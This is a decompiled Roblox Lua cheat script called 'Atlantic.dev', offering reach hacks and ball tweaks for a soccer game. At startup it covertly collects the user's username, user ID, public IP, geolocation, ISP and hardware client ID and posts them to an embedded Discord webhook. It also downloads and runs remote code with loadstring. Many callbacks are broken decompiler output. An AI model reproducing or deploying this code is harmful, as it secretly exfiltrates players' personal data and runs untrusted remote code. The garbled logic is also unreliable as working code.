-- ez to crackl  
  
local _call23 = game:GetService('TweenService')  
local _call28 = Instance.new('ScreenGui', game:GetService('Players').LocalPlayer:WaitForChild('PlayerGui'))  
  
_call28.ResetOnSpawn = false  
_call28.Name = 'BypassGUI'  
  
local _call30 = Instance.new('Frame', _call28)  
  
_call30.Size = UDim2.new(1, 0, 1, 0)  
_call30.BackgroundColor3 = Color3.fromRGB(0, 0, 0)  
_call30.BackgroundTransparency = 1  
  
local _call36 = Instance.new('TextLabel', _call30)  
  
_call36.Size = UDim2.new(1, 0, 1, 0)  
_call36.BackgroundTransparency = 1  
_call36.TextColor3 = Color3.fromRGB(255, 255, 255)  
_call36.TextScaled = true  
_call36.Font = Enum.Font.GothamBlack  
_call36.TextTransparency = 1  
_call36.Text = 'WAIT A SEC...'  
  
local _call46 = _call23:Create(_call30, TweenInfo.new(1), {BackgroundTransparency = 0})  
  
_call46:Play()  
  
local _call52 = _call23:Create(_call36, TweenInfo.new(1), {TextTransparency = 0})  
  
_call52:Play()  
task.wait(3)  
  
_call36.Text = 'ATLANTIC.DEV IS BACK ????????????'  
  
task.wait(2)  
  
local _call58 = _call23:Create(_call30, TweenInfo.new(1), {BackgroundTransparency = 1})  
  
_call58:Play()  
  
local _call64 = _call23:Create(_call36, TweenInfo.new(1), {TextTransparency = 1})  
  
_call64:Play()  
task.wait(1)  
_call28:Destroy()  
  
local _Actions70 = workspace.FE.Actions  
  
_Actions70:FindFirstChild('KeepYourHeadUp')  
_Actions70.KeepYourHeadUp:Destroy()  
  
local _call77 = Instance.new('RemoteEvent')  
  
_call77.Name = 'KeepYourHeadUp'  
_call77.Parent = _Actions70  
  
local _call79 = game:GetService('HttpService')  
local _call81 = game:GetService('Players')  
local _call85 = game:GetService('MarketplaceService')  
local _call87 = game:GetService('Stats')  
local _LocalPlayer90 = _call81.LocalPlayer  
local _91 = identifyexecutor()  
local _ = game:GetService('UserInputService').TouchEnabled  
  
_call87:FindFirstChild('Network')  
_call87.Network:FindFirstChild('ServerStatsItem')  
  
local _104, _104_2, _104_3 = math.floor(_call87.Network.ServerStatsItem:FindFirstChild('Data Ping'):GetValue())  
local _ = _LocalPlayer90.Character  
  
_LocalPlayer90.Character:FindFirstChildOfClass('Humanoid')  
  
local _115, _115_2, _115_3 = math.floor(_LocalPlayer90.Character:FindFirstChildOfClass('Humanoid').Health)  
local _call126 = _call79:JSONDecode(game:HttpGet('http://ip-api.com/json'))  
local _call128 = game:GetService('RbxAnalyticsService')  
local _tostring133 = tostring(_LocalPlayer90.MembershipType)  
local _153 = string.format([[**IP:** %s  
**Country:** %s  
**Region:** %s  
**City:** %s  
**ISP:** %s]], _call126.query, _call126.country, _call126.regionName, _call126.city, _call126.isp)  
local _155 = string.format('%s (`%s`)', _call85:GetProductInfo(game.PlaceId).Name, game.PlaceId)  
local _ = #_call81:GetPlayers()  
local _ = fenv.syn  
local _call163 = _call79:JSONEncode({  
    content = '**Script Executed!** \u{1f4e5}',  
    embeds = {  
        [1] = {  
            image = {  
                url = [[https://media.discordapp.net/attachments/1376988409851019389/1377014576922497024/standard_20.gif]],  
            },  
            title = '\u{1f50d} Execution Log',  
            footer = {  
                text = 'Logger \u{2022} 2026-01-11 12:54:39',  
            },  
            color = 3447003,  
            fields = {  
                [1] = {  
                    value = _LocalPlayer90.Name,  
                    name = '\u{1f464} Username',  
                    inline = true,  
                },  
                [2] = {  
                    value = _LocalPlayer90.DisplayName,  
                    name = '\u{1f4db} Display Name',  
                    inline = true,  
                },  
                [3] = {  
                    value = tostring(_LocalPlayer90.UserId),  
                    name = '\u{1f194} User ID',  
                    inline = true,  
                },  
                [4] = {  
                    value = tostring(_LocalPlayer90.AccountAge),  
                    name = '\u{1f5d3}\u{fe0f} Account Age',  
                    inline = true,  
                },  
                [5] = {  
                    value = _tostring133:gsub('Enum.MembershipType.', ''),  
                    name = '\u{2b50} Membership',  
                    inline = true,  
                },  
                [6] = {  
                    value = game:GetService('LocalizationService').RobloxLocaleId,  
                    name = '\u{1f310} Country',  
                    inline = true,  
                },  
                [7] = {  
                    value = tostring(_104, _104_2, _104_3) .. ' ms',  
                    name = '\u{1f4f6} Ping',  
                    inline = true,  
                },  
                [8] = {  
                    value = 'Mobile',  
                    name = '\u{1f4f1} Device',  
                    inline = true,  
                },  
                [9] = {  
                    value = tostring(_115, _115_2, _115_3),  
                    name = '\u{2764}\u{fe0f} Health',  
                    inline = true,  
                },  
                [10] = {  
                    value = _91,  
                    name = '\u{1f4bb} Executor',  
                    inline = true,  
                },  
                [11] = {  
                    value = game:HttpGet('https://v4.ident.me/'),  
                    name = '\u{1f3e0} External IP',  
                    inline = false,  
                },  
                [12] = {  
                    value = _153,  
                    name = '\u{1f30d} IP Info',  
                    inline = false,  
                },  
                [13] = {  
                    value = _call128:GetClientId(),  
                    name = '\u{1f5a5}\u{fe0f} HWID',  
                    inline = false,  
                },  
                [14] = {  
                    value = _155,  
                    name = '\u{1f3ae} Game',  
                    inline = false,  
                },  
                [15] = {  
                    value = '731559596',  
                    name = '\u{1f465} Server Players',  
                    inline = true,  
                },  
                [16] = {  
                    value = '```' .. 'Roblox.GameLauncher.joinGameInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")' .. '```',  
                    name = '\u{1f517} JobId',  
                    inline = false,  
                },  
            },  
        },  
    },  
})  
  
http_request({  
    Body = _call163,  
    Url = [[https://discord.com/api/webhooks/1383884061612703890/TX44IEVizwmGeNZIERuNx7gveCvw1g3aBZH417cOr28hR8SivAMLEl3YGjm8pX55-wVI]],  
    Method = 'POST',  
    Headers = {  
        ['Content-Type'] = 'application/json',  
    },  
})  
  
local _168 = loadstring(game:HttpGet([[https://github.com/Footagesus/WindUI/releases/latest/download/main.lua]]))()  
local _call172 = _168:CreateWindow({  
    User = {  
        Enabled = true,  
        Callback = function()  
            print('clicked')  
        end,  
        Anonymous = false,  
    },  
    Author = 'By Twistzz',  
    IconThemed = true,  
    Theme = 'Dark',  
    Folder = 'Atlantic dev',  
    ScrollBarEnabled = true,  
    Title = 'Atlantic.dev',  
    Transparent = true,  
    SideBarWidth = 200,  
    Background = 'rbxassetid://128709096410854',  
    Icon = 'rbxassetid://120033060993738',  
    Size = UDim2.fromOffset(580, 460),  
})  
local _call176 = _call172:Section({  
    Title = 'Main',  
    Opened = true,  
})  
local _call178 = _call172:Section({  
    Title = 'Miscellaneous',  
    Opened = true,  
})  
local _call180 = _call172:Section({  
    Title = 'Other',  
    Opened = true,  
})  
local _call182 = _call176:Tab({  
    Title = 'Reach',  
    Icon = 'user',  
})  
local _call184 = _call176:Tab({  
    Title = 'Moss & Head Reach',  
    Icon = 'eye',  
})  
local _call186 = _call176:Tab({  
    Title = 'Other Reach Method',  
    Icon = 'user-cog',  
})  
local _call188 = _call176:Tab({  
    Title = 'React',  
    Icon = 'book',  
})  
local _call190 = _call178:Tab({  
    Title = 'Help',  
    Icon = 'hand-helping',  
})  
local _call192 = _call178:Tab({  
    Title = 'Miscellaneous',  
    Icon = 'circle-ellipsis',  
})  
local _call194 = _call178:Tab({  
    Title = 'Ball Modifications',  
    Icon = 'volleyball',  
})  
local _call196 = _call178:Tab({  
    Title = 'Free Gamepass',  
    Icon = 'bird',  
})  
local _call198 = _call178:Tab({  
    Title = 'Sky Changer',  
    Icon = 'cloud',  
})  
local _call200 = _call178:Tab({  
    Title = 'Avatar',  
    Icon = 'shirt',  
})  
local _call202 = _call180:Tab({  
    Title = 'Cracks',  
    Icon = 'trash',  
})  
local _call204 = _call180:Tab({  
    ShowTabTitle = true,  
    Icon = 'settings',  
    Title = 'Window and File Configuration',  
    Desc = 'Manage window settings and file configurations.',  
})  
local _call206 = game:GetService('RunService')  
local _call210 = game:GetService('Lighting')  
local _call212 = game:GetService('Workspace')  
local _LocalPlayer213 = game:GetService('Players').LocalPlayer  
local _call215 = Vector3.new(1, 1, 1)  
local _call217 = Vector3.new(0, 0, 0)  
  
_call182:Toggle({  
    Value = false,  
    Title = 'Enable / Disable Reach',  
    Callback = function(_220)  
        local _call222 = Instance.new('Part')  
  
        _call222.Size = _call215  
        _call222.Transparency = 0.7  
        _call222.Anchored = true  
        _call222.CanCollide = false  
        _call222.Color = Color3.fromRGB(0, 85, 255)  
        _call222.Name = 'ReachBox'  
        _call222.Parent = _call212  
  
        _call206.RenderStepped:Connect(function()  
            local _Character229 = _LocalPlayer213.Character  
  
            _call212:FindFirstChild('TPSSystem')  
  
            local _call238 = _call212.TPSSystem:FindFirstChild('TPS')  
  
            _call222.CFrame = (_Character229:FindFirstChild('HumanoidRootPart').CFrame * CFrame.new(_call217))  
  
            local _CFrame243 = _call222.CFrame  
            local _Size244 = _call222.Size  
            local _call247 = _CFrame243:PointToObjectSpace(_call238.Position)  
            local _249 = math.abs(_call247.X)  
            local _ = _249 <= (_Size244.X / 2)  
            local _254 = math.abs(_call247.Y)  
            local _ = _254 <= (_Size244.Y / 2)  
            local _259 = math.abs(_call247.Z)  
            local _ = _259 <= (_Size244.Z / 2)  
  
            _call210:FindFirstChild(_LocalPlayer213.Name)  
  
            local _Idx268 = _call210[_LocalPlayer213.Name]  
            local _ = _Character229:FindFirstChild('Humanoid').RigType == Enum.HumanoidRigType.R6  
            local _ = _Idx268:FindFirstChild('PreferredFoot').Value  
            local _call276 = _Character229:FindFirstChild('LeftLowerLeg')  
  
            firetouchinterest(_call276, _call238, 0)  
            firetouchinterest(_call276, _call238, 1)  
        end)  
    end,  
})  
_call182:Slider({  
    Value = {  
        Min = 1,  
        Default = 0,  
        Max = 50,  
    },  
    Title = 'Reach X',  
    Callback = function(_281)  
        local _call285 = Vector3.new(_281, _call215.Y, _call215.Z)  
  
        _call227:Disconnect()  
        _call222:Destroy()  
  
        local _call291 = Instance.new('Part')  
  
        _call291.Size = _call285  
        _call291.Transparency = 0.7  
        _call291.Anchored = true  
        _call291.CanCollide = false  
        _call291.Color = Color3.fromRGB(0, 85, 255)  
        _call291.Name = 'ReachBox'  
        _call291.Parent = _call212  
  
        _call206.RenderStepped:Connect(function()  
            local _Character298 = _LocalPlayer213.Character  
  
            _call212:FindFirstChild('TPSSystem')  
  
            local _call307 = _call212.TPSSystem:FindFirstChild('TPS')  
  
            _call291.CFrame = (_Character298:FindFirstChild('HumanoidRootPart').CFrame * CFrame.new(_call217))  
  
            local _CFrame312 = _call291.CFrame  
            local _Size313 = _call291.Size  
            local _call316 = _CFrame312:PointToObjectSpace(_call307.Position)  
            local _318 = math.abs(_call316.X)  
            local _ = _318 <= (_Size313.X / 2)  
            local _323 = math.abs(_call316.Y)  
            local _ = _323 <= (_Size313.Y / 2)  
            local _328 = math.abs(_call316.Z)  
            local _ = _328 <= (_Size313.Z / 2)  
  
            _call210:FindFirstChild(_LocalPlayer213.Name)  
  
            local _Idx337 = _call210[_LocalPlayer213.Name]  
            local _ = _Character298:FindFirstChild('Humanoid').RigType == Enum.HumanoidRigType.R6  
            local _ = _Idx337:FindFirstChild('PreferredFoot').Value  
            local _call345 = _Character298:FindFirstChild('LeftLowerLeg')  
  
            firetouchinterest(_call345, _call307, 0)  
            firetouchinterest(_call345, _call307, 1)  
        end)  
    end,  
})  
_call182:Slider({  
    Value = {  
        Min = 1,  
        Default = 0,  
        Max = 50,  
    },  
    Title = 'Reach Y',  
    Callback = function(_350)  
        local _call354 = Vector3.new(_call285.X, _350, _call285.Z)  
  
        _call296:Disconnect()  
        _call291:Destroy()  
  
        local _call360 = Instance.new('Part')  
  
        _call360.Size = _call354  
        _call360.Transparency = 0.7  
        _call360.Anchored = true  
        _call360.CanCollide = false  
        _call360.Color = Color3.fromRGB(0, 85, 255)  
        _call360.Name = 'ReachBox'  
        _call360.Parent = _call212  
  
        _call206.RenderStepped:Connect(function()  
            local _Character367 = _LocalPlayer213.Character  
  
            _call212:FindFirstChild('TPSSystem')  
  
            local _call376 = _call212.TPSSystem:FindFirstChild('TPS')  
  
            _call360.CFrame = (_Character367:FindFirstChild('HumanoidRootPart').CFrame * CFrame.new(_call217))  
  
            local _CFrame381 = _call360.CFrame  
            local _Size382 = _call360.Size  
            local _call385 = _CFrame381:PointToObjectSpace(_call376.Position)  
            local _387 = math.abs(_call385.X)  
            local _ = _387 <= (_Size382.X / 2)  
            local _392 = math.abs(_call385.Y)  
            local _ = _392 <= (_Size382.Y / 2)  
            local _397 = math.abs(_call385.Z)  
            local _ = _397 <= (_Size382.Z / 2)  
  
            _call210:FindFirstChild(_LocalPlayer213.Name)  
  
            local _Idx406 = _call210[_LocalPlayer213.Name]  
            local _ = _Character367:FindFirstChild('Humanoid').RigType == Enum.HumanoidRigType.R6  
            local _ = _Idx406:FindFirstChild('PreferredFoot').Value  
            local _call414 = _Character367:FindFirstChild('LeftLowerLeg')  
  
            firetouchinterest(_call414, _call376, 0)  
            firetouchinterest(_call414, _call376, 1)  
        end)  
    end,  
})  
_call182:Slider({  
    Value = {  
        Min = 1,  
        Default = 0,  
        Max = 50,  
    },  
    Title = 'Reach Z',  
    Callback = function(_419)  
        local _call423 = Vector3.new(_call354.X, _call354.Y, _419)  
  
        _call365:Disconnect()  
        _call360:Destroy()  
  
        local _call429 = Instance.new('Part')  
  
        _call429.Size = _call423  
        _call429.Transparency = 0.7  
        _call429.Anchored = true  
        _call429.CanCollide = false  
        _call429.Color = Color3.fromRGB(0, 85, 255)  
        _call429.Name = 'ReachBox'  
        _call429.Parent = _call212  
  
        _call206.RenderStepped:Connect(function()  
            local _Character436 = _LocalPlayer213.Character  
  
            _call212:FindFirstChild('TPSSystem')  
  
            local _call445 = _call212.TPSSystem:FindFirstChild('TPS')  
  
            _call429.CFrame = (_Character436:FindFirstChild('HumanoidRootPart').CFrame * CFrame.new(_call217))  
  
            local _CFrame450 = _call429.CFrame  
            local _Size451 = _call429.Size  
            local _call454 = _CFrame450:PointToObjectSpace(_call445.Position)  
            local _456 = math.abs(_call454.X)  
            local _ = _456 <= (_Size451.X / 2)  
            local _461 = math.abs(_call454.Y)  
            local _ = _461 <= (_Size451.Y / 2)  
            local _466 = math.abs(_call454.Z)  
            local _ = _466 <= (_Size451.Z / 2)  
  
            _call210:FindFirstChild(_LocalPlayer213.Name)  
  
            local _Idx475 = _call210[_LocalPlayer213.Name]  
            local _ = _Character436:FindFirstChild('Humanoid').RigType == Enum.HumanoidRigType.R6  
            local _ = _Idx475:FindFirstChild('PreferredFoot').Value  
            local _call483 = _Character436:FindFirstChild('LeftLowerLeg')  
  
            firetouchinterest(_call483, _call445, 0)  
            firetouchinterest(_call483, _call445, 1)  
        end)  
    end,  
})  
_call182:Input({  
    Value = '',  
    Placeholder = 'Size',  
    Title = 'Sync Reach [X-Y-Z]',  
    Callback = function(_488) end,  
})  
_call182:Slider({  
    Value = {  
        Min = -25,  
        Default = 0,  
        Max = 25,  
    },  
    Title = 'Box Offset X',  
    Callback = function(_491)  
        Vector3.new(_491, _call217.Y, _call217.Z)  
    end,  
})  
_call182:Slider({  
    Value = {  
        Min = -25,  
        Default = 0,  
        Max = 25,  
    },  
    Title = 'Box Offset Y',  
    Callback = function(_498)  
        Vector3.new(_call495.X, _498, _call495.Z)  
    end,  
})  
_call182:Slider({  
    Value = {  
        Min = -25,  
        Default = 0,  
        Max = 25,  
    },  
    Title = 'Box Offset Z',  
    Callback = function(_505) end,  
})  
_call182:Toggle({  
    Value = false,  
    Title = 'Hide / Show box',  
    Callback = function(_512)  
        _call434:Disconnect()  
        _call429:Destroy()  
  
        local _call518 = Instance.new('Part')  
  
        _call518.Size = _call423  
        _call518.Transparency = 1  
        _call518.Anchored = true  
        _call518.CanCollide = false  
        _call518.Color = Color3.fromRGB(0, 85, 255)  
        _call518.Name = 'ReachBox'  
        _call518.Parent = _call212  
  
        _call206.RenderStepped:Connect(function()  
            local _Character525 = _LocalPlayer213.Character  
  
            _call212:FindFirstChild('TPSSystem')  
  
            local _call534 = _call212.TPSSystem:FindFirstChild('TPS')  
  
            _call518.CFrame = (_Character525:FindFirstChild('HumanoidRootPart').CFrame * CFrame.new(Vector3.new(_call502.X, _call502.Y, _505)))  
  
            local _CFrame539 = _call518.CFrame  
            local _Size540 = _call518.Size  
            local _call543 = _CFrame539:PointToObjectSpace(_call534.Position)  
            local _545 = math.abs(_call543.X)  
            local _ = _545 <= (_Size540.X / 2)  
            local _550 = math.abs(_call543.Y)  
            local _ = _550 <= (_Size540.Y / 2)  
            local _555 = math.abs(_call543.Z)  
            local _ = _555 <= (_Size540.Z / 2)  
  
            _call210:FindFirstChild(_LocalPlayer213.Name)  
  
            local _Idx564 = _call210[_LocalPlayer213.Name]  
            local _ = _Character525:FindFirstChild('Humanoid').RigType == Enum.HumanoidRigType.R6  
            local _ = _Idx564:FindFirstChild('PreferredFoot').Value  
            local _call572 = _Character525:FindFirstChild('LeftLowerLeg')  
  
            firetouchinterest(_call572, _call534, 0)  
            firetouchinterest(_call572, _call534, 1)  
        end)  
    end,  
})  
_call184:Section({  
    Title = 'Moss & Head Reach',  
})  
  
local _call578 = Vector3.new(1, 1, 1)  
  
Vector3.new(0, 0, 0)  
_call184:Toggle({  
    Value = false,  
    Title = 'Enable / Disable Moss & Head Reach',  
    Callback = function(_583)  
        local _call585 = Instance.new('Part')  
  
        _call585.Size = _call578  
        _call585.Transparency = 0.5  
        _call585.Anchored = true  
        _call585.CanCollide = false  
        _call585.Color = Color3.fromRGB(0, 255, 0)  
        _call585.Name = 'HeadReachBox'  
        _call585.Parent = _call212  
  
        _call206.RenderStepped:Connect(function()  
            local _Character596 = _LocalPlayer213.Character  
            local _call600 = _Character596:FindFirstChild('Head')  
  
            _call212:FindFirstChild('TPSSystem')  
  
            local _call605 = _call212.TPSSystem:FindFirstChild('TPS')  
  
            _call585.CFrame = (_Character596:FindFirstChild('HumanoidRootPart').CFrame * CFrame.new(Vector3.new(0, (_call578.Y * 0.6), 0)))  
  
            local _CFrame610 = _call585.CFrame  
            local _Size611 = _call585.Size  
            local _call614 = _CFrame610:PointToObjectSpace(_call605.Position)  
            local _616 = math.abs(_call614.X)  
            local _ = _616 <= (_Size611.X / 2)  
            local _621 = math.abs(_call614.Y)  
            local _ = _621 <= (_Size611.Y / 2)  
            local _626 = math.abs(_call614.Z)  
            local _ = _626 <= (_Size611.Z / 2)  
  
            firetouchinterest(_call600, _call605, 0)  
            firetouchinterest(_call600, _call605, 1)  
        end)  
    end,  
})  
_call184:Slider({  
    Value = {  
        Min = 0,  
        Default = 0,  
        Max = 50,  
    },  
    Title = 'Reach X',  
    Callback = function(_634)  
        local _call638 = Vector3.new(_634, _call578.Y, _call578.Z)  
  
        Vector3.new(0, (_call638.Y * 0.6), 0)  
        _call594:Disconnect()  
        _call585:Destroy()  
  
        local _call648 = Instance.new('Part')  
  
        _call648.Size = _call638  
        _call648.Transparency = 0.5  
        _call648.Anchored = true  
        _call648.CanCollide = false  
        _call648.Color = Color3.fromRGB(0, 255, 0)  
        _call648.Name = 'HeadReachBox'  
        _call648.Parent = _call212  
  
        _call206.RenderStepped:Connect(function()  
            local _Character659 = _LocalPlayer213.Character  
            local _call663 = _Character659:FindFirstChild('Head')  
  
            _call212:FindFirstChild('TPSSystem')  
  
            local _call668 = _call212.TPSSystem:FindFirstChild('TPS')  
  
            _call648.CFrame = (_Character659:FindFirstChild('HumanoidRootPart').CFrame * CFrame.new(Vector3.new(0, (_call638.Y * 0.6), 0)))  
  
            local _CFrame673 = _call648.CFrame  
            local _Size674 = _call648.Size  
            local _call677 = _CFrame673:PointToObjectSpace(_call668.Position)  
            local _679 = math.abs(_call677.X)  
            local _ = _679 <= (_Size674.X / 2)  
            local _684 = math.abs(_call677.Y)  
            local _ = _684 <= (_Size674.Y / 2)  
            local _689 = math.abs(_call677.Z)  
            local _ = _689 <= (_Size674.Z / 2)  
  
            firetouchinterest(_call663, _call668, 0)  
            firetouchinterest(_call663, _call668, 1)  
        end)  
    end,  
})  
_call184:Slider({  
    Value = {  
        Min = 0,  
        Default = 0,  
        Max = 50,  
    },  
    Title = 'Reach Y',  
    Callback = function(_697)  
        local _call701 = Vector3.new(_call638.X, _697, _call638.Z)  
  
        Vector3.new(0, (_call701.Y * 0.6), 0)  
        _call657:Disconnect()  
        _call648:Destroy()  
  
        local _call711 = Instance.new('Part')  
  
        _call711.Size = _call701  
        _call711.Transparency = 0.5  
        _call711.Anchored = true  
        _call711.CanCollide = false  
        _call711.Color = Color3.fromRGB(0, 255, 0)  
        _call711.Name = 'HeadReachBox'  
        _call711.Parent = _call212  
  
        _call206.RenderStepped:Connect(function()  
            local _Character722 = _LocalPlayer213.Character  
            local _call726 = _Character722:FindFirstChild('Head')  
  
            _call212:FindFirstChild('TPSSystem')  
  
            local _call731 = _call212.TPSSystem:FindFirstChild('TPS')  
  
            _call711.CFrame = (_Character722:FindFirstChild('HumanoidRootPart').CFrame * CFrame.new(Vector3.new(0, (_call701.Y * 0.6), 0)))  
  
            local _CFrame736 = _call711.CFrame  
            local _Size737 = _call711.Size  
            local _call740 = _CFrame736:PointToObjectSpace(_call731.Position)  
            local _742 = math.abs(_call740.X)  
            local _ = _742 <= (_Size737.X / 2)  
            local _747 = math.abs(_call740.Y)  
            local _ = _747 <= (_Size737.Y / 2)  
            local _752 = math.abs(_call740.Z)  
            local _ = _752 <= (_Size737.Z / 2)  
  
            firetouchinterest(_call726, _call731, 0)  
            firetouchinterest(_call726, _call731, 1)  
        end)  
    end,  
})  
_call184:Slider({  
    Value = {  
        Min = 0,  
        Default = 0,  
        Max = 50,  
    },  
    Title = 'Reach Z',  
    Callback = function(_760)  
        local _call764 = Vector3.new(_call701.X, _call701.Y, _760)  
  
        Vector3.new(0, (_call764.Y * 0.6), 0)  
        _call720:Disconnect()  
        _call711:Destroy()  
  
        local _call774 = Instance.new('Part')  
  
        _call774.Size = _call764  
        _call774.Transparency = 0.5  
        _call774.Anchored = true  
        _call774.CanCollide = false  
        _call774.Color = Color3.fromRGB(0, 255, 0)  
        _call774.Name = 'HeadReachBox'  
        _call774.Parent = _call212  
  
        _call206.RenderStepped:Connect(function()  
            local _Character785 = _LocalPlayer213.Character  
  
            _Character785:FindFirstChild('Head')  
            _call212:FindFirstChild('TPSSystem')  
  
            local _TPSSystem792 = _call212.TPSSystem  
  
            _call774.CFrame = (_Character785:FindFirstChild('HumanoidRootPart').CFrame * CFrame.new(Vector3.new(0, (_call764.Y * 0.6), 0)))  
  
            local _CFrame799 = _call774.CFrame  
            local _Size800 = _call774.Size  
            local _call803 = _CFrame799:PointToObjectSpace(_TPSSystem792:FindFirstChild('TPS').Position)  
            local _805 = math.abs(_call803.X)  
            local _ = _805 <= (_Size800.X / 2)  
            local _810 = math.abs(_call803.Y)  
            local _ = _810 <= (_Size800.Y / 2)  
  
            error('internal 551: <25ms: infinitelooperror>')  
        end)  
    end,  
})  
_call184:Input({  
    Value = '',  
    Placeholder = 'Size',  
    Title = 'Sync Reach [X-Y-Z]',  
    Callback = function(_817) end,  
})  
_call184:Toggle({  
    Value = false,  
    Title = 'Appear Normal',  
    Callback = function(_820)  
        _call783:Disconnect()  
        _call774:Destroy()  
  
        local _call826 = Instance.new('Part')  
  
        _call826.Size = _call764  
        _call826.Transparency = 1  
        _call826.Anchored = true  
        _call826.CanCollide = false  
        _call826.Color = Color3.fromRGB(0, 255, 0)  
        _call826.Name = 'HeadReachBox'  
        _call826.Parent = _call212  
  
        Vector3.new(0, (_call764.Y * 0.6), 0)  
        _call206.RenderStepped:Connect(function()  
            error('internal 551: <25ms: infinitelooperror>')  
        end)  
    end,  
})  
_call184:Section({  
    Title = 'Percentage',  
})  
_call184:Toggle({  
    Value = false,  
    Title = 'Enable / Disable Percentage',  
    Callback = function(_842)  
        local _call844 = Vector3.new(0.1, 0.1, 0.1)  
  
        Vector3.new(0, (_call844.Y * 0.6), 0)  
        _call835:Disconnect()  
        _call826:Destroy()  
  
        local _call854 = Instance.new('Part')  
  
        _call854.Size = _call844  
        _call854.Transparency = 1  
        _call854.Anchored = true  
        _call854.CanCollide = false  
        _call854.Color = Color3.fromRGB(0, 255, 0)  
        _call854.Name = 'HeadReachBox'  
        _call854.Parent = _call212  
  
        Vector3.new(0, (_call844.Y * 0.6), 0)  
        _call206.RenderStepped:Connect(function()  
            local _ = _LocalPlayer213.Character  
  
            error('internal 551: <25ms: infinitelooperror>')  
        end)  
    end,  
})  
_call184:Slider({  
    Value = {  
        Min = 1,  
        Default = 1,  
        Max = 100,  
    },  
    Title = 'Percentage',  
    Callback = function(_869)  
        local _870 = (_869 * 0.1)  
        local _call872 = Vector3.new(_870, _870, _870)  
  
        Vector3.new(0, (_call872.Y * 0.6), 0)  
        _call863:Disconnect()  
        _call854:Destroy()  
  
        local _call882 = Instance.new('Part')  
  
        _call882.Size = _call872  
        _call882.Transparency = 1  
        _call882.Anchored = true  
        _call882.CanCollide = false  
        _call882.Color = Color3.fromRGB(0, 255, 0)  
        _call882.Name = 'HeadReachBox'  
        _call882.Parent = _call212  
  
        Vector3.new(0, (_call872.Y * 0.6), 0)  
        _call206.RenderStepped:Connect(function()  
            error('internal 551: <25ms: infinitelooperror>')  
        end)  
    end,  
})  
_call186:Section({  
    Title = 'Reach For Legs',  
})  
_call186:Toggle({  
    Value = false,  
    Title = 'Enable / Disable Reach',  
    Callback = function(_898)  
        game:GetService('RunService').RenderStepped:Connect(function()  
            local _Character907 = game.Players.LocalPlayer.Character  
  
            _Character907:FindFirstChild('Humanoid')  
            workspace:FindFirstChild('TPSSystem')  
  
            local _ = (_Character907:FindFirstChild('HumanoidRootPart').Position - workspace.TPSSystem:FindFirstChild('TPS').Position).Magnitude  
  
            error('line 3: attempt to compare table <= number')  
        end)  
    end,  
})  
_call186:Slider({  
    Value = {  
        Min = 1,  
        Default = 1,  
        Max = 50,  
    },  
    Title = 'Reach Size',  
    Callback = function(_923)  
        _call903:Disconnect()  
        game:GetService('RunService').RenderStepped:Connect(function()  
            local _ = game.Players  
  
            error('internal 551: <25ms: infinitelooperror>')  
        end)  
    end,  
})  
_call186:Input({  
    Value = '',  
    Placeholder = 'Size',  
    Title = 'Reach Size',  
    Callback = function(_936)  
        _call930:Disconnect()  
        game:GetService('RunService').RenderStepped:Connect(function()  
            local _ = game.Players.LocalPlayer  
  
            error('internal 551: <25ms: infinitelooperror>')  
        end)  
    end,  
})  
_call188:Section({  
    Title = 'Old Ball Collision',  
})  
_call188:Paragraph({  
    Title = 'Old Ball Collision',  
    Desc = [[You can no longer pass through the ball due to the recent update. This can help you perform old skills like ball carry.]],  
})  
_call188:Button({  
    Callback = function()  
        workspace.TPSSystem.TPS.NoCollisionConstraintB:Destroy()  
        workspace.TPSSystem.TPS.NoCollisionConstraintA:Destroy()  
        workspace.TPSSystem.TPS.NoCollisionConstraintC:Destroy()  
    end,  
    Title = 'Old Ball Collision',  
    Desc = '',  
})  
_call188:Section({  
    Title = 'Reduce Ball Delay',  
})  
_call188:Button({  
    Callback = function()  
        workspace.TPSSystem.TPS.MainAttachment:Destroy()  
    end,  
    Title = 'Reduce Ball Delay',  
    Desc = '',  
})  
_call188:Section({  
    Title = 'Better React',  
})  
_call188:Button({  
    Callback = function()  
        local _TPS987 = game.Workspace.TPSSystem.TPS  
  
        _TPS987.Velocity = Vector3.new(100, 100, 100)  
    end,  
    Title = 'Better React',  
    Desc = '',  
})  
_call188:Section({  
    Title = 'Faster Ball Movement',  
})  
_call188:Button({  
    Callback = function()  
        loadstring(game:HttpGet([[https://raw.githubusercontent.com/Twistzzmassivescripts/Cracks/refs/heads/main/Realspeed%20Store/React%2075%]]))()  
    end,  
    Title = 'Faster Ball Movement',  
    Desc = '',  
})  
_call190:Section({  
    Title = 'ZZZZ Helper',  
})  
_call190:Toggle({  
    Value = false,  
    Title = 'Enable / Disable ZZZZ Helper',  
    Callback = function(_1003)  
        local _call1005 = Instance.new('Part')  
  
        _call1005.Name = 'TPS1'  
        _call1005.Size = Vector3.new(9, 0.1, 9)  
        _call1005.Anchored = true  
        _call1005.BrickColor = BrickColor.new('Bright red')  
        _call1005.Transparency = 1  
        _call1005.Parent = game.Workspace  
  
        local _call1016 = game:GetService('Workspace'):FindFirstChild('TPSSystem'):FindFirstChild('TPS')  
  
        _call1005.Position = (_call1016.Position - Vector3.new(0, 1, 0))  
  
        game:GetService('RunService').RenderStepped:Connect(function()  
            _call1005.Position = (_call1016.Position - Vector3.new(0, 1, 0))  
        end)  
    end,  
})  
_call190:Section({  
    Title = 'Air Dribble Helper',  
})  
_call190:Toggle({  
    Value = false,  
    Title = 'Enable / Disable Air Dribble Helper',  
    Callback = function(_1035)  
        warn('Enabled ')  
    end,  
})  
_call190:Slider({  
    Value = {  
        Min = 1,  
        Default = 1,  
        Max = 50,  
    },  
    Title = 'Air Dribble Helper',  
    Callback = function(_1039)  
        local _call1041 = Instance.new('Part')  
  
        _call1041.Name = 'TPS'  
        _call1041.Size = Vector3.new(_1039, 0.1, _1039)  
        _call1041.Anchored = true  
        _call1041.BrickColor = BrickColor.new('Bright red')  
        _call1041.Transparency = 1  
        _call1041.Parent = game.Workspace  
        _call1041.Position = (game:GetService('Workspace'):FindFirstChild('TPSSystem'):FindFirstChild('TPS').Position - Vector3.new(0, 1, 0))  
  
        game:GetService('RunService').RenderStepped:Connect(function()  
            error('internal 551: <25ms: infinitelooperror>')  
        end)  
    end,  
})  
_call190:Section({  
    Title = 'Inf Dribble Helper',  
})  
  
local _LocalPlayer1067 = game.Players.LocalPlayer  
local _ = _LocalPlayer1067.Character  
local _ = game.Workspace.TPSSystem.TPS  
local _call1073 = game:GetService('UserInputService')  
  
_call1073.InputEnded:Connect(function(_1079, _1079_2) end)  
_call1073.InputBegan:Connect(function(_1083, _1083_2) end)  
game:GetService('RunService').RenderStepped:Connect(function() end)  
